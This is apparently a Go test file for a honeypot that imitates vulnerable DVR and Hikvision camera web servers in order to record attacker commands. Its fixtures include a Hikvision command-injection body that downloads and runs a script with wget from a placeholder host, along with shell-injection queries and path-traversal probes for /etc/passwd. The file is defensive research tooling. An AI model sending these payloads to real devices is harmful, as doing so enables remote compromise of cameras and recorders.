package uchttpd

import (
	"errors"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestUcHttpdResponses(t *testing.T) {
	app := App{}

	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	resp := app.Respond(req, nil, nil)
	if resp.Status != http.StatusOK || resp.Header.Get("Server") != serverHeader {
		t.Fatalf("GET / => status=%d server=%q", resp.Status, resp.Header.Get("Server"))
	}
	if !strings.Contains(string(resp.Body), "NETSurveillance WEB") {
		t.Errorf("GET / body missing NETSurveillance WEB: %q", string(resp.Body))
	}

	var gotMethod, gotUser, gotCmd string
	run := func(method, user, cmd string) (string, string) {
		gotMethod, gotUser, gotCmd = method, user, cmd
		return "uid=0(root)\n", ""
	}
	shellReq := httptest.NewRequest(http.MethodGet, "/shell?id", http.NoBody)
	shellResp := app.Respond(shellReq, nil, run)
	if shellResp.Status != http.StatusOK || !strings.Contains(string(shellResp.Body), "uid=0(root)") {
		t.Fatalf("GET /shell?id => status=%d body=%q", shellResp.Status, string(shellResp.Body))
	}
	if gotMethod != "hisilicon-dvr-shell" || gotUser != "root" || gotCmd != "id" {
		t.Errorf("runner got (%q, %q, %q)", gotMethod, gotUser, gotCmd)
	}

	devReq := httptest.NewRequest(http.MethodGet, "/device.rsp?opt=user&cmd=list", http.NoBody)
	devResp := app.Respond(devReq, nil, run)
	if devResp.Status != http.StatusOK || !strings.Contains(string(devResp.Body), `"uid":"admin"`) {
		t.Errorf("GET /device.rsp => status=%d body=%q", devResp.Status, string(devResp.Body))
	}

	rceCmd := `A=$(uname -m);case "$A" in i?86) F=i586;;esac;echo RUPYOK`
	rceReq := httptest.NewRequest(http.MethodGet, "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc="+url.QueryEscape(rceCmd), http.NoBody)
	rceResp := app.Respond(rceReq, nil, run)
	if rceResp.Status != http.StatusOK || !strings.Contains(string(rceResp.Body), "uid=0(root)") {
		t.Errorf("GET /device.rsp mdc => status=%d body=%q", rceResp.Status, string(rceResp.Body))
	}
	if gotMethod != "uchttpd-device-rce" || gotUser != "root" || gotCmd != rceCmd {
		t.Errorf("device.rsp rce runner got (%q, %q, %q), want (%q, %q, %q)", gotMethod, gotUser, gotCmd, "uchttpd-device-rce", "root", rceCmd)
	}

	// Raw semicolons in the query string must also survive (url.ParseQuery would drop them).
	rawCmd := "cd+/tmp;echo+RUPYOK"
	rawReq := httptest.NewRequest(http.MethodGet, "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc="+rawCmd, http.NoBody)
	app.Respond(rawReq, nil, run)
	if gotMethod != "uchttpd-device-rce" || gotUser != "root" || gotCmd != "cd /tmp;echo RUPYOK" {
		t.Errorf("device.rsp raw semicolon runner got (%q, %q, %q)", gotMethod, gotUser, gotCmd)
	}

	cgiReq := httptest.NewRequest(http.MethodGet, "/cgi-bin/hi3510/param.cgi", http.NoBody)
	cgiResp := app.Respond(cgiReq, nil, run)
	if cgiResp.Status != http.StatusOK || !strings.Contains(string(cgiResp.Body), "HI3520D") {
		t.Errorf("GET /cgi-bin/hi3510/param.cgi => status=%d body=%q", cgiResp.Status, string(cgiResp.Body))
	}

	hikBody := `<?xml version="1.0" encoding="UTF-8"?><language>$(cd /tmp;wget http://198.51.100.2:8000/p.sh -O p.sh;sh p.sh)</language>`
	hikReq := httptest.NewRequest(http.MethodPut, "/SDK/webLanguage", strings.NewReader(hikBody))
	hikResp := app.Respond(hikReq, []byte(hikBody), run)
	if hikResp.Status != http.StatusOK || !strings.Contains(string(hikResp.Body), "<statusString>OK</statusString>") {
		t.Errorf("PUT /SDK/webLanguage => status=%d body=%q", hikResp.Status, string(hikResp.Body))
	}
	if gotMethod != "hikvision-weblanguage" || gotUser != "root" || gotCmd != "cd /tmp;wget http://198.51.100.2:8000/p.sh -O p.sh;sh p.sh" {
		t.Errorf("hikvision runner got (%q, %q, %q)", gotMethod, gotUser, gotCmd)
	}
}

func TestUcHttpdTraversalUsesVFSAndReturns404(t *testing.T) {
	app := App{}
	files := map[string][]byte{
		"/etc/passwd": []byte("root:x:0:0:root:/root:/bin/sh\n"),
	}
	attachVFS := func(req *http.Request) *http.Request {
		return webapp.WithFileReader(req, func(_, p string) ([]byte, error) {
			if data, ok := files[p]; ok {
				return data, nil
			}
			return nil, errors.Join(fs.ErrNotExist)
		})
	}
	var ranCmds []string
	var submissions []string
	run := func(method, user, cmd string) (string, string) {
		ranCmds = append(ranCmds, method+"|"+user+"|"+cmd)
		return "", ""
	}
	withRec := func(req *http.Request) *http.Request {
		req = attachVFS(req)
		return webapp.WithSubmissionRecorder(req, func(method, user, submitted string) {
			submissions = append(submissions, method+"|"+user+"|"+submitted)
		})
	}

	// Genuine traversal to existing VFS file serves file content without calling shell.
	req := withRec(httptest.NewRequest(http.MethodGet, "/../../../../etc/passwd", http.NoBody))
	resp := app.Respond(req, nil, run)
	if resp.Status != http.StatusOK || string(resp.Body) != "root:x:0:0:root:/root:/bin/sh\n" {
		t.Fatalf("traversal /etc/passwd => status=%d body=%q", resp.Status, string(resp.Body))
	}
	if len(ranCmds) != 0 {
		t.Errorf("traversal invoked shell commands: %v", ranCmds)
	}
	if len(submissions) != 1 || submissions[0] != "uchttpd-traversal|root|/etc/passwd" {
		t.Errorf("submissions = %v", submissions)
	}

	// Missing files, directory root traversal, and non-traversal ".." strings all return 404.
	for _, p := range []string{
		"/../../../../boot.ini",
		"/@fs/../../../../../../",
		"/static../boot.ini",
		"/..;/..;/etc/passwd",
		"/..%5c..%5cboot.ini",
	} {
		r := withRec(httptest.NewRequest(http.MethodGet, p, http.NoBody))
		got := app.Respond(r, nil, run)
		if got.Status != http.StatusNotFound {
			t.Errorf("GET %s => status=%d body=%q, want 404", p, got.Status, string(got.Body))
		}
		if strings.Contains(string(got.Body), "cat:") || strings.Contains(string(got.Body), "sh:") {
			t.Errorf("GET %s leaked shell error: %q", p, string(got.Body))
		}
	}
	if len(ranCmds) != 0 {
		t.Errorf("traversal probes invoked shell commands: %v", ranCmds)
	}

	connResp := app.Respond(httptest.NewRequest(http.MethodConnect, "http://example.invalid:443", http.NoBody), nil, run)
	if connResp.Status != http.StatusMethodNotAllowed || connResp.Header.Get("Server") != serverHeader {
		t.Errorf("CONNECT => status=%d server=%q", connResp.Status, connResp.Header.Get("Server"))
	}
}
